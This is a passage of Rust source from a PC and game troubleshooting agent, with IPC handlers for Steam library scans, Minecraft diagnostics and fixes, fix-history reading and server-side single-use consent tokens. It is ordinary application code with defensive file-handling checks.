      "last_scan": crate::scanner::engine::last_scan(),
  })
}

/// One line at boot saying what this agent loaded.
pub(crate) fn log_boot_summary() {
  let status = knowledge_status();
  let diagnostics = status["diagnostics"]
    .as_array()
    .cloned()
    .unwrap_or_default();
  let count = |source: &str| diagnostics.iter().filter(|d| d["source"] == source).count();
  let disk_enabled = status["disk_diagnostics_enabled"] == true;
  info!(
    agent_version = env!("CARGO_PKG_VERSION"),
    catalog_version = status["catalog"]["version"].as_str().unwrap_or("none"),
    cached_packages = status["catalog"]["cached_packages"].as_u64().unwrap_or(0),
    index_rows = status["catalog"]["index_rows"].as_u64().unwrap_or(0),
    diagnostics_builtin = count("builtin"),
    diagnostics_disk = count("disk"),
    disk_diagnostics = if disk_enabled {
      "signature-verified"
    } else {
      "disabled (no signing key)"
    },
    "boot summary"
  );
}

async fn handle_knowledge_status(id: serde_json::Value) -> JsonRpcResponse {
  match tokio::task::spawn_blocking(knowledge_status).await {
    Ok(status) => JsonRpcResponse::success(id, status),
    Err(e) => JsonRpcResponse::error(id, INTERNAL_ERROR, format!("knowledge status failed: {e}")),
  }
}

/// Validate a name (app name, service name, process name) against a strict
/// allowlist pattern: alphanumeric, dots, hyphens, underscores, spaces only.
/// Rejects any shell metacharacters that could enable injection.
///
/// Retained as a hardening utility + regression guard (see test) even though
/// the legacy `execute_fix` helpers that used it were removed in FIX-H.
#[allow(dead_code)]
fn validate_name(name: &str) -> Result<(), String> {
  if name.is_empty() {
    return Err("name is empty".into());
  }
  if name.len() > 256 {
    return Err("name exceeds 256 characters".into());
  }
  for ch in name.chars() {
    if !(ch.is_alphanumeric() || ch == '.' || ch == '-' || ch == '_' || ch == ' ') {
      return Err(format!("name contains forbidden character: '{ch}'"));
    }
  }
  Ok(())
}

/// Store or clear the runtime cloud bearer token handed over authenticated local
/// IPC from the desktop Rust shell (in-memory only, zeroized on drop, never
/// persisted or logged — D-10, #204).
fn handle_set_auth_token(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let token = match params.and_then(|p| p.get("token")) {
    None | Some(serde_json::Value::Null) => None,
    Some(serde_json::Value::String(s)) => Some(s.clone()),
    Some(_) => {
      return JsonRpcResponse::error(id, INVALID_PARAMS, "token must be a string or null");
    }
  };

  let configured = token.as_deref().is_some_and(|s| !s.trim().is_empty());
  if let Err(err) = crate::routing::set_cloud_auth_token(token) {
    return JsonRpcResponse::error(id, INVALID_PARAMS, err);
  }
  info!(configured, "updated runtime cloud auth token");
  JsonRpcResponse::success(id, serde_json::json!({ "configured": configured }))
}

/// Maximum bytes read from `outcomes.jsonl` for `get_history` (2 MiB cap).
const MAX_HISTORY_READ_BYTES: u64 = 2 * 1024 * 1024;
/// Maximum history entries returned per `get_history` IPC call.
const MAX_HISTORY_LIMIT: usize = 100;

/// Verify a directory exists, is a real directory, and is not a symlink or
/// Windows reparse point.
fn is_safe_real_dir(path: &std::path::Path) -> bool {
  let Ok(meta) = std::fs::symlink_metadata(path) else {
    return false;
  };
  if meta.file_type().is_symlink() || !meta.file_type().is_dir() {
    return false;
  }
  #[cfg(windows)]
  {
    use std::os::windows::fs::MetadataExt;
    const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
    if meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0 {
      return false;
    }
  }
  true
}

/// Read recent fix outcomes from a JSONL audit log safely (O_NOFOLLOW/reparse-safe,
/// UTF-8 tail-seek safe, bounded size, newest-first, normalized for both desktop
/// ActivityFeed and audit callers) (#205).
fn read_fix_history_from_path(path: &std::path::Path, limit: usize) -> Vec<serde_json::Value> {
  use std::io::{Read, Seek, SeekFrom};

  let limit = limit.clamp(1, MAX_HISTORY_LIMIT);
  let Ok(meta) = std::fs::symlink_metadata(path) else {
    return vec![];
  };
  if meta.file_type().is_symlink() || !meta.is_file() {
    warn!(path = %path.display(), "skipping non-regular or symlinked outcomes.jsonl");
    return vec![];
  }
  #[cfg(windows)]
  {
    use std::os::windows::fs::MetadataExt;
    const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
    if meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0 {
      warn!(path = %path.display(), "skipping Windows reparse point outcomes.jsonl");
      return vec![];
    }
  }

  let mut opts = std::fs::OpenOptions::new();
  opts.read(true);
  #[cfg(unix)]
  {
    use std::os::unix::fs::OpenOptionsExt;
    opts.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
  }
  let Ok(mut file) = opts.open(path) else {
    return vec![];
  };
  let Ok(fmeta) = file.metadata() else {
    return vec![];
  };
  if !fmeta.is_file() {
    return vec![];
  }

  // If the file exceeds our cap, seek near the tail, read raw bytes (never
  // failing on a mid-codepoint UTF-8 split), and discard the truncated leading line.
  let sought = if fmeta.len() > MAX_HISTORY_READ_BYTES {
    file
      .seek(SeekFrom::End(-(MAX_HISTORY_READ_BYTES as i64)))
      .is_ok()
  } else {
    false
  };
  let mut raw = Vec::new();
  if file
    .take(MAX_HISTORY_READ_BYTES)
    .read_to_end(&mut raw)
    .is_err()
  {
    return vec![];
  }
  let slice: &[u8] = if sought {
    match raw.iter().position(|&b| b == b'\n') {
      Some(pos) => &raw[pos + 1..],
      None => return vec![],
    }
  } else {
    &raw
  };
  let buf = String::from_utf8_lossy(slice);

  let mut entries: Vec<serde_json::Value> = buf
    .lines()
    .rev()
    .filter_map(|line| {
      let trimmed = line.trim();
      if trimmed.is_empty() {
        return None;
      }
      let mut val = serde_json::from_str::<serde_json::Value>(trimmed).ok()?;
      let obj = val.as_object_mut()?;
      let success = obj
        .get("success")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
      let rolled_back = obj
        .get("rolled_back")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
      if !obj.contains_key("outcome") {
        let outcome = if success {
          "success"
        } else if rolled_back {
          "rollback"
        } else {
          "failure"
        };
        obj.insert("outcome".into(), serde_json::Value::String(outcome.into()));
      }
      if !obj.contains_key("package_id") {
        let label = obj
          .get("fix_package_id")
          .and_then(|v| v.as_str())
          .filter(|s| !s.is_empty())
          .or_else(|| {
            obj
              .get("fix_summary")
              .and_then(|v| v.as_str())
              .filter(|s| !s.is_empty())
          })
          .or_else(|| obj.get("issue_id").and_then(|v| v.as_str()))
          .unwrap_or("Unknown fix")
          .to_string();
        obj.insert("package_id".into(), serde_json::Value::String(label));
      }
      if !obj.contains_key("execution_time_seconds") {
        obj.insert("execution_time_seconds".into(), serde_json::json!(0));
      }
      Some(val)
    })
    .take(limit)
    .collect();
  entries.shrink_to_fit();
  entries
}

async fn handle_get_history(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let limit = params
    .and_then(|p| p.get("limit"))
    .and_then(serde_json::Value::as_u64)
    .unwrap_or(20)
    .clamp(1, MAX_HISTORY_LIMIT as u64) as usize;

  let Some(home) = dirs::home_dir() else {
    return JsonRpcResponse::success(id, serde_json::json!([]));
  };
  let entries = tokio::task::spawn_blocking(move || {
    let base = home.join(".justfixit");
    let audit = base.join("audit");
    if !is_safe_real_dir(&base) || !is_safe_real_dir(&audit) {
      return vec![];
    }
    read_fix_history_from_path(&audit.join("outcomes.jsonl"), limit)
  })
  .await
  .unwrap_or_default();
  JsonRpcResponse::success(id, serde_json::Value::Array(entries))
}

fn handle_get_settings(id: serde_json::Value) -> JsonRpcResponse {
  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "auto_start": false,
        "notifications": true
    }),
  )
}

/// Read-only Steam library scan, ranked by the user's own playtime.
///
/// `top` bounds the reply because a large library would otherwise dominate an
/// IPC message; the ranking is what makes a bound safe, since the games a user
/// complains about are the ones they actually play.
fn handle_steam_scan(params: Option<&serde_json::Value>, id: serde_json::Value) -> JsonRpcResponse {
  let top = params
    .and_then(|p| p.get("top"))
    .and_then(serde_json::Value::as_u64)
    .unwrap_or(50) as usize;

  let install = crate::steam::scan();
  let games: Vec<serde_json::Value> = install
    .top_by_playtime(top)
    .iter()
    .map(|g| {
      serde_json::json!({
        "app_id": g.app_id,
        "name": g.name,
        "install_dir": g.install_dir,
        "launch_options": g.launch_options,
        "playtime_minutes": g.playtime_minutes,
      })
    })
    .collect();

  JsonRpcResponse::success(
    id,
    serde_json::json!({
      "steam_root": install.steam_root,
      "library_roots": install.library_roots,
      "games_installed": install.games.len(),
      "games": games,
    }),
  )
}

/// Turn a user's sentence into ranked causes, each with the fix that addresses it.
///
/// Accepts `symptom` as free text ("why won't my steam game start") rather than
/// an enum, because that is what a user types. An unrecognised sentence is an
/// explicit error listing what IS understood — guessing a symptom sends the
/// whole diagnosis down the wrong branch, which is worse than saying "I don't
/// know what you mean".
fn handle_steam_diagnose(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  use crate::steam::diagnostics::{CrashEvidence, Symptom, diagnose};

  let text = params
    .and_then(|p| p.get("symptom"))
    .and_then(serde_json::Value::as_str)
    .unwrap_or("");

  let Some(symptom) = Symptom::from_text(text) else {
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      format!(
        "could not tell what is wrong from {text:?}. Say it the way you would to a person — \
         for example \"it won't start\", \"it crashes\", or \"I just get a black screen\"."
      ),
    );
  };

  let focus = params
    .and_then(|p| p.get("app_id"))
    .and_then(serde_json::Value::as_str);

  // Crash evidence comes from the caller (the WER/event-log scanner already
  // collects it) so this handler stays platform-neutral and testable.
  let crashing: Vec<(String, usize)> = params
    .and_then(|p| p.get("crashing_executables"))
    .and_then(serde_json::Value::as_array)
    .map(|arr| {
      arr
        .iter()
        .filter_map(|e| {
          let name = e.get("name")?.as_str()?.to_lowercase();
          let count = e
            .get("count")
            .and_then(serde_json::Value::as_u64)
            .unwrap_or(1) as usize;
          Some((name, count))
        })
        .collect()
    })
    .unwrap_or_default();

  let install = crate::steam::scan();
  let issues = diagnose(
    symptom,
    &install,
    &CrashEvidence {
      crashing_executables: crashing,
    },
    focus,
  );

  JsonRpcResponse::success(
    id,
    serde_json::json!({
      "symptom": format!("{symptom:?}"),
      "games_considered": install.games.len(),
      "issues": issues,
    }),
  )
}

/// Start a game and watch it, so a fix can be confirmed without asking the user.
///
/// This is the only part of the repair path that tests the OUTCOME rather than
/// the change. Everything else proves a file moved; this proves the game opens.
///
/// Deliberately a separate verb: launching a game is disruptive, so it happens
/// on request and never as a silent step inside `apply_fix`.
async fn handle_steam_verify_launch(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let Some(app_id) = params
    .and_then(|p| p.get("app_id"))
    .and_then(serde_json::Value::as_str)
  else {
    return JsonRpcResponse::error(id, INVALID_PARAMS, "app_id is required");
  };

  // Prefer an explicit hint; otherwise derive one from the detected install
  // directory, since Steam does not tell us the executable name.
  let install = crate::steam::scan();
  let hint = params
    .and_then(|p| p.get("process_hint"))
    .and_then(serde_json::Value::as_str)
    .map(str::to_string)
    .or_else(|| {
      install
        .games
        .iter()
        .find(|g| g.app_id == app_id)
        .and_then(|g| g.install_dir.as_ref())
        .and_then(|d| d.rsplit(['/', '\\']).next())
        .map(str::to_string)
    });

  let Some(hint) = hint else {
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "could not work out which process to watch for; pass process_hint",
    );
  };

  let window = params
    .and_then(|p| p.get("window_seconds"))
    .and_then(serde_json::Value::as_u64)
    .unwrap_or(45)
    .clamp(5, 180);

  match crate::steam::verify::launch_and_observe(app_id, &hint, window).await {
    Ok(obs) => JsonRpcResponse::success(id, serde_json::to_value(obs).unwrap_or_default()),
    Err(e) => JsonRpcResponse::error(id, INVALID_PARAMS, e),
  }
}

fn handle_minecraft_detect_instances(id: serde_json::Value) -> JsonRpcResponse {
  use justfixit_minecraft_native::instance_detector::{DetectionResult, InstanceDetector};
  let detector = InstanceDetector::new();
  let results = detector.detect_all_extended();
  let json_results: Vec<serde_json::Value> = results
    .iter()
    .map(|result| match result {
      DetectionResult::JavaEdition(inst) => {
        serde_json::json!({
            "type": "java_edition",
            "path": inst.path.display().to_string(),
            "launcher": format!("{}", inst.launcher),
            "name": inst.name,
            "minecraft_version": inst.minecraft_version,
            "loader_type": format!("{}", inst.loader_type),
            "mod_count": inst.mod_count,
            "has_crash_reports": inst.has_crash_reports,
        })
      }
      DetectionResult::BedrockDetected(bedrock) => {
        serde_json::json!({
            "type": "bedrock_detected",
            "path": bedrock.path.display().to_string(),
            "message": bedrock.message,
        })
      }
    })
    .collect();
  JsonRpcResponse::success(id, serde_json::json!(json_results))
}

/// Total physical RAM in bytes.
///
/// `System::new_all()` refreshes every process, disk, network interface and
/// component just to read one number — on a busy Mac that is seconds of work,
/// and it ran on every Minecraft scan. Refresh memory only.
fn total_memory_bytes() -> u64 {
  use sysinfo::{MemoryRefreshKind, RefreshKind, System};
  let sys =
    System::new_with_specifics(RefreshKind::new().with_memory(MemoryRefreshKind::new().with_ram()));
  sys.total_memory()
}

/// First detected Java-edition instance, found on a blocking thread.
/// First detected Java-edition instance (blocking; see `first_java_instance_path`).
fn detect_minecraft_instance() -> Option<String> {
  use justfixit_minecraft_native::instance_detector::InstanceDetector;
  InstanceDetector::new()
    .detect_all()
    .first()
    .map(|inst| inst.path.display().to_string())
}

async fn first_java_instance_path() -> Option<String> {
  use justfixit_minecraft_native::instance_detector::InstanceDetector;
  tokio::task::spawn_blocking(|| {
    InstanceDetector::new()
      .detect_all()
      .first()
      .map(|inst| inst.path.display().to_string())
  })
  .await
  .ok()
  .flatten()
}

/// Structured `.jfx` packages in the synced catalog cache, newest version per
/// `package_id`, as raw JSON. Nothing here is trusted yet: every candidate is
/// signature-checked again before it can replace an embedded package.
fn load_catalog_package_overrides(
  cache_dir: &std::path::Path,
) -> justfixit_minecraft_native::repair::PackageOverrides {
  use justfixit_minecraft_native::repair::version_newer;
  const MAX_PACKAGE_BYTES: u64 = 1024 * 1024;

  fn walk(dir: &std::path::Path, depth: usize, out: &mut Vec<std::path::PathBuf>) {
    if depth > 4 {
      return;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
      return;
    };
    for entry in entries.flatten() {
      let path = entry.path();
      if path.is_dir() {
        walk(&path, depth + 1, out);
      } else if path.extension().is_some_and(|e| e == "jfx") {
        out.push(path);
      }
    }
  }

  let mut files = Vec::new();
  for tier in ["vendor", "community", "experimental"] {
    walk(&cache_dir.join(tier), 0, &mut files);
  }

  let mut best: std::collections::HashMap<String, (String, String)> = Default::default();
  for path in files {
    if std::fs::metadata(&path)
      .map(|m| m.len())
      .unwrap_or(u64::MAX)
      > MAX_PACKAGE_BYTES
    {
      continue;
    }
    let Ok(src) = std::fs::read_to_string(&path) else {
      continue;
    };
    let Ok(v) = serde_json::from_str::<serde_json::Value>(&src) else {
      continue;
    };
    let (Some(id), Some(ver)) = (
      v.get("package_id").and_then(|x| x.as_str()),
      v.get("version").and_then(|x| x.as_str()),
    ) else {
      continue;
    };
    let newer = best.get(id).is_none_or(|(cur, _)| version_newer(ver, cur));
    if newer {
      best.insert(id.to_string(), (ver.to_string(), src));
    }
  }
  best.into_iter().map(|(id, (_, src))| (id, src)).collect()
}

/// Server-side bound on a Minecraft scan. It sits below the desktop's 60 s
/// client budget so the person gets this specific answer instead of a generic
/// timeout. (The blocking task cannot be cancelled; it finishes on its own.)
const MINECRAFT_SCAN_BUDGET: std::time::Duration = std::time::Duration::from_secs(45);

/// Scan a Minecraft instance for issues and return them in a problem-list
/// shape the Tauri UI can render directly.
///
/// RC audit P0-1 (scanner-side). The generic agent scanner has no
/// `ScanCategory::Minecraft` arm, so `minecraft_scan` / `minecraft_check_*`
/// previously fell through to `ScanCategory::All` — generic system noise
/// labelled "minecraft" in the UI. This handler delegates directly to
/// `MinecraftDiagnostics::diagnose` (the same path the CLI binary uses)
/// and maps `DiagnosticIssue` → UI `{id, title, description, severity,
/// category}` fields. Severity maps to a 0-100 score so the existing
/// `severityColor()` JS helper in Minecraft.svelte keeps working.
///
/// Params (all optional): `{ "instance_path"?: string }`. Auto-detects
/// the first Java-edition instance if omitted.
fn minecraft_category_slug(category: &justfixit_minecraft_core::IssueCategory) -> String {
  format!("{category:?}")
    .chars()
    .flat_map(|c| {
      if c.is_uppercase() {
        vec!['_', c.to_ascii_lowercase()]
      } else {
        vec![c]
      }
    })
    .collect::<String>()
    .trim_start_matches('_')
    .to_string()
}

/// Compute a deterministic, order-independent content-hashed issue ID
/// (`minecraft-<category>-<12-hex>`) from `(category_slug, normalized_description,
/// sorted_affected_mods)`.
///
/// Using a content hash instead of positional index `idx` guarantees that even
/// if scan order shifts between `minecraft_scan_issues` and `minecraft_apply_fix`,
/// the consented `problem_id` always targets the exact same issue (or fails closed).
fn minecraft_issue_id(issue: &justfixit_minecraft_core::DiagnosticIssue) -> String {
  use sha2::{Digest, Sha256};

  let category_slug = minecraft_category_slug(&issue.category);
  let normalized_desc = issue
    .description
    .split_whitespace()
    .collect::<Vec<_>>()
    .join(" ")
    .to_ascii_lowercase();
  let mut sorted_mods: Vec<String> = issue
    .affected_mods
    .iter()
    .map(|m| m.trim().to_ascii_lowercase())
    .filter(|m| !m.is_empty())
    .collect();
  sorted_mods.sort();
  sorted_mods.dedup();

  let mut hasher = Sha256::new();
  hasher.update(category_slug.as_bytes());
  hasher.update(b"\n");
  hasher.update(normalized_desc.as_bytes());
  for m in &sorted_mods {
    hasher.update(b"\n");
    hasher.update(m.as_bytes());
  }
  let digest = hasher.finalize();
  let short_hex: String = digest[..6].iter().map(|b| format!("{b:02x}")).collect();
  format!("minecraft-{category_slug}-{short_hex}")
}

/// Narrow a freshly diagnosed Minecraft report to ONLY the single consented
/// `problem_id` when the caller supplies one.
///
/// Narrows BOTH `report.issues` AND `report.suggestions` to the matched issue
/// and fails closed if `problem_id` is empty or does not match any issue in the
/// diagnosed report so a stale/unknown ID never silently applies unrelated fixes.
fn scope_minecraft_report_to_problem_id(
  mut report: justfixit_minecraft_core::DiagnosticReport,
  problem_id: Option<&str>,
) -> Result<justfixit_minecraft_core::DiagnosticReport, String> {
  let Some(raw_id) = problem_id else {
    return Ok(report);
  };
  let target = raw_id.trim();
  if target.is_empty() {
    return Err("problem_id must not be empty".to_string());
  }
  let matched = report
    .issues
    .iter()
    .find(|issue| minecraft_issue_id(issue) == target)
    .cloned();
  match matched {
    Some(issue) => {
      let matched_category = issue.category.clone();
      report.issues = vec![issue];
      report
        .suggestions
        .retain(|s| s.category == matched_category);
      Ok(report)
    }
    None => Err(format!(
      "unknown Minecraft problem_id '{target}' — refusing to apply unrelated fixes"
    )),
  }
}

/// Compute effective `skip_deps` for `minecraft_apply_fix`: when scoped to a
/// single `problem_id` that is NOT `MissingDependency`, suppress dependency
/// downloads so unrelated mod-dependency phases never run alongside a targeted
/// crash/memory/Java fix.
fn effective_minecraft_skip_deps(
  requested_skip_deps: bool,
  scoped_problem_id: Option<&str>,
  report: &justfixit_minecraft_core::DiagnosticReport,
) -> bool {
  if requested_skip_deps {
    return true;
  }
  if scoped_problem_id.is_some() {
    return !report
      .issues
      .iter()
      .any(|i| i.category == justfixit_minecraft_core::IssueCategory::MissingDependency);
  }
  false
}

async fn handle_minecraft_scan_issues(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  use justfixit_minecraft_core::IssueSeverity;
  use justfixit_minecraft_native::{NativeArchiveReader, NativeFileSystem};

  let explicit_path = params
    .and_then(|p| p.get("instance_path"))
    .and_then(|v| v.as_str())
    .map(String::from);

  let instance_path: String = if let Some(p) = explicit_path {
    match validate_minecraft_instance_path(&p) {
      Ok(validated) => validated,
      Err(reason) => return JsonRpcResponse::error(id, INVALID_PARAMS, reason),
    }
  } else {
    match first_java_instance_path().await {
      Some(path) => path,
      None => {
        // No instance detected = no issues. The UI handles the empty case
        // ("Your Minecraft looks great!"); we don't treat absence as error.
        return JsonRpcResponse::success(
          id,
          serde_json::json!({
              "instance_path": null,
              "problems": [],
              "issues_total": 0,
              "issues_critical": 0,
              "issues_warning": 0,
              "issues_info": 0,
          }),
        );
      }
    }
  };

  let diag_path = instance_path.clone();
  let diagnose_task = tokio::task::spawn_blocking(move || {
    use justfixit_minecraft_core::orchestrator::MinecraftDiagnostics;
    let fs = NativeFileSystem;
    let ar = NativeArchiveReader;
    let system_ram = total_memory_bytes();
    MinecraftDiagnostics::diagnose(&diag_path, system_ram, &fs, &ar)
  });
  let diagnose_result = match tokio::time::timeout(MINECRAFT_SCAN_BUDGET, diagnose_task).await {
    Ok(joined) => joined,
    Err(_) => {
      warn!(instance_path = %instance_path, "minecraft scan exceeded its budget");
      return JsonRpcResponse::error(
        id,
        INTERNAL_ERROR,
        format!(
          "timed out: checking Minecraft took longer than {}s",
          MINECRAFT_SCAN_BUDGET.as_secs()
        ),
      );
    }
  };

  let report = match diagnose_result {
    Ok(r) => r,
    Err(e) => {
      return JsonRpcResponse::error(
        id,
        INTERNAL_ERROR,
        format!("minecraft scan task failed: {e}"),
      );
    }
  };

  // Map DiagnosticIssue → UI problem shape.
  // The UI expects: { id, title, description, severity (0-100), category }.
  let problems: Vec<serde_json::Value> = report
    .issues
    .iter()
    .map(|issue| {
      let category_slug = minecraft_category_slug(&issue.category);
      let issue_id = minecraft_issue_id(issue);
      let title = match issue.category {
        justfixit_minecraft_core::IssueCategory::OutOfMemory => "Out of memory",
        justfixit_minecraft_core::IssueCategory::MissingDependency => "Missing mod dependency",
        justfixit_minecraft_core::IssueCategory::LoaderMismatch => "Loader mismatch",
        justfixit_minecraft_core::IssueCategory::MixinConflict => "Mixin conflict",
        justfixit_minecraft_core::IssueCategory::JavaVersion => "Java version mismatch",
        justfixit_minecraft_core::IssueCategory::ModConflict => "Mod conflict",
        justfixit_minecraft_core::IssueCategory::VersionIncompatibility => {
          "Mod version incompatible"
        }
        justfixit_minecraft_core::IssueCategory::CrashDetected => "Crash detected",
        _ => "Minecraft issue",
      };
      let severity_score: u8 = match issue.severity {
        IssueSeverity::Critical => 90,
        IssueSeverity::Warning => 55,
        IssueSeverity::Info => 15,
      };
      serde_json::json!({
          "id": issue_id,
          "title": title,
          "description": issue.description,
          "severity": severity_score,
          "category": category_slug,
          "affected_mods": issue.affected_mods,
      })
    })
    .collect();

  let critical = report
    .issues
    .iter()
    .filter(|i| matches!(i.severity, IssueSeverity::Critical))
    .count();
  let warning = report
    .issues
    .iter()
    .filter(|i| matches!(i.severity, IssueSeverity::Warning))
    .count();
  let info = report
    .issues
    .iter()
    .filter(|i| matches!(i.severity, IssueSeverity::Info))
    .count();

  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "instance_path": instance_path,
        "problems": problems,
        "issues_total": report.issues.len(),
        "issues_critical": critical,
        "issues_warning": warning,
        "issues_info": info,
    }),
  )
}

/// Mint a single-use Minecraft consent token and store it server-side.
///
/// SEC-CRIT-1: this is the first half of the two-step Minecraft fix gate.
/// The Tauri command calls this IPC before calling `minecraft_apply_fix`.
/// The handler mints a cryptographically random token, stores it in
/// `AI_CONSENT_TOKENS` under `MINECRAFT_CONSENT_KEY` (replacing any prior
/// un-consumed slot), and returns the token to the caller.
///
/// `minecraft_apply_fix` then looks up and CONSUMES that stored token and
/// compares it (constant-time) against the caller-supplied value. Because
/// `expected` comes from server state and the slot is consumed on use,
/// a replayed or caller-forged token is always refused.
/// Mint a server-side single-use consent token for a `discover_and_fix` call.
///
/// Params: `{ "problem_id": str }` — required. The token is keyed by `problem_id`
/// and stored in `AI_CONSENT_TOKENS`. `handle_discover_and_fix` consumes it
/// (single-use, constant-time) — the caller never mints or stores a token.
/// Mirrors the `propose_fix` + `handle_request_minecraft_consent` pattern
/// (29-05 server-side-consent invariant, T-32-10/T-32-11).
fn handle_request_discover_consent(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let problem_id = match params
    .and_then(|p| p.get("problem_id"))
    .and_then(|v| v.as_str())
  {
    Some(pid) if !pid.is_empty() => pid.to_string(),
    _ => {
      return JsonRpcResponse::error(id, INVALID_PARAMS, "problem_id is required");
    }
  };

  if problem_id.starts_with(RESERVED_CONSENT_KEY_PREFIX) {
    warn!(
      problem_id = %problem_id,
      "rejected discover consent request: problem_id uses reserved internal namespace"
    );
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "problem_id must not start with the reserved '__' namespace prefix",
    );
  }

  let token = generate_consent_token();
  match store_consent_token(discover_consent_key(&problem_id), token.clone(), None) {
    Ok(()) => {
      info!(problem_id = %problem_id, "discover consent token minted and stored server-side");
      JsonRpcResponse::success(id, serde_json::json!({ "consent_token": token }))
    }
    Err(e) => {
      error!(error = %e, "consent token store error");
      JsonRpcResponse::error(id, INTERNAL_ERROR, e)
    }
  }
}

fn handle_request_minecraft_consent(id: serde_json::Value) -> JsonRpcResponse {
  // generate_consent_token() is CSPRNG-only (no clock fallback) — see fn def.
  let token = generate_consent_token();
  match store_consent_token(MINECRAFT_CONSENT_KEY.to_string(), token.clone(), None) {
    Ok(()) => {
      info!("minecraft consent token minted and stored server-side");
      JsonRpcResponse::success(id, serde_json::json!({ "consent_token": token }))
    }
    Err(e) => {
      error!(error = %e, "consent token store error");
      JsonRpcResponse::error(id, INTERNAL_ERROR, e)
    }
  }
}

/// Mint a server-side single-use consent token for a `rollback_fix` call
/// (pick-list #7).
///
/// Params: `{ "snapshot_name": str, "changed_paths"?: [str] }`. The token is
/// CSPRNG-generated server-side and stored under a key bound to the exact
/// rollback target (snapshot name + path-set digest), so it can never be
/// replayed against a different snapshot or path set. `handle_rollback_fix`
/// looks it up, consumes it, and compares constant-time. Mirrors the
/// `handle_request_discover_consent` / `handle_request_minecraft_consent`
/// server-side-consent pattern (29-05 invariant).
fn handle_request_rollback_consent(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let snapshot_name = match params
    .and_then(|p| p.get("snapshot_name"))
    .and_then(|v| v.as_str())
  {
    Some(s) if !s.is_empty() => s.to_string(),
    _ => return JsonRpcResponse::error(id, INVALID_PARAMS, "snapshot_name is required"),
  };
  let changed_paths: Vec<String> = params
    .and_then(|p| p.get("changed_paths"))
    .and_then(|v| v.as_array())
    .map(|arr| {
      arr
        .iter()
        .filter_map(|v| v.as_str().map(String::from))
        .collect()
    })
    .unwrap_or_default();

  let token = generate_consent_token();
  match store_consent_token(
    rollback_consent_key(&snapshot_name, &changed_paths),
    token.clone(),
    None,
  ) {
    Ok(()) => {
      info!(snapshot_name = %snapshot_name, "rollback consent token minted and stored server-side");
      JsonRpcResponse::success(id, serde_json::json!({ "consent_token": token }))
    }
    Err(e) => {
      error!(error = %e, "consent token store error");
      JsonRpcResponse::error(id, INTERNAL_ERROR, e)
    }
  }
}

/// Apply JFX-package fixes to a Minecraft instance, library-style.
///
/// Safety gates (T-29-13, T-29-14, T-29-15 / 29-05-PLAN.md Option A):
///   - Kill-switch check (T-29-14): an engaged kill switch aborts before any side effect.
///   - Consent-token check (T-29-13 / SEC-CRIT-1): the caller must first call
///     `request_minecraft_consent`, which mints a CSPRNG token and stores it server-side.
///     `minecraft_apply_fix` looks up + CONSUMES that stored token and compares it
///     (constant-time) against the supplied value. `expected` comes from server state,
///     never from the caller — a replayed or forged token is always refused.
///   - Abort on snapshot failure (T-29-15): in non-dry-run, a failed pre-flight snapshot is
///     a hard abort rather than warn+proceed — we need a rollback net before writing files.
///   - Auto-rollback on fix failure (T-29-15): when `outcome.rollback_required` (a package
///     failed after it began writing; ADR 0001 §4a) and a snapshot
///     exists, the instance directory is automatically restored from the snapshot.
///
/// RC audit P0-1 (docs/audits/2026-05-28-RC-READINESS.md). The previous
/// `minecraft_fix` Tauri command routed through the legacy `execute_fix`
/// helper (since removed in FIX-H), which had no `minecraft-*` branch and
/// silently returned "no fix available." This handler instead:
///
///   1. Checks safety gates (kill switch + consent) before any side effect.
///   2. Detects (or accepts) the Minecraft instance path.
///   3. Runs `MinecraftDiagnostics::diagnose` to gather issues.
///   4. Creates a mandatory pre-flight APFS snapshot (aborts on failure in non-dry-run).
///   5. Calls `minecraft_native::repair::apply_fixes` which runs each JFX
///      package through `JfxExecutor` + the `MinecraftRepairOps` native
///      handler. Signatures are Ed25519-verified inside that path (P0-2);
///      no env key → fail-closed.
///   6. On failure, auto-rolls back to the pre-flight snapshot.
///   7. Returns the structured `RepairOutcome` + the snapshot id + rolled_back flag.
///
/// Params: `{ "consent_token": string, "instance_path"?: string, "dry_run"?: bool,
///            "skip_deps"?: bool }`
/// `consent_token` is required. `instance_path` defaults to the first detected
/// Java-edition instance.
async fn handle_minecraft_apply_fix(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  use justfixit_minecraft_native::{NativeArchiveReader, NativeFileSystem};

  // ── Safety gates: kill switch + consent (BEFORE any side effect) ─────
  // Mirror the discover_and_fix gate construction (ipc_server.rs:1268).
  // ConsentGate::token(expected, provided) validates via constant-time eq;
  // an empty token or mismatch returns ConsentInvalid immediately.
  let consent_token = match params
    .and_then(|p| p.get("consent_token"))
    .and_then(|v| v.as_str())
  {
    Some(t) if !t.is_empty() => t.to_string(),
    _ => {
      return JsonRpcResponse::error(
        id,
        INVALID_PARAMS,
        "consent_token is required for minecraft_apply_fix",
      );
    }
  };

  let backup_scope = match parse_optional_backup_scope(params) {
    Ok(Some(scope)) => scope,
    Ok(None) => crate::agent::snapshot::BackupScope::TargetedFiles,
    Err(msg) => return JsonRpcResponse::error(id, INVALID_PARAMS, msg),
  };

  // SEC-CRIT-1: look up and CONSUME the server-minted token (constant-time + TTL) (#193).
  if let Err(msg) = consume_consent_token(MINECRAFT_CONSENT_KEY, &consent_token) {
    warn!("minecraft_apply_fix: consent check failed: {msg}");
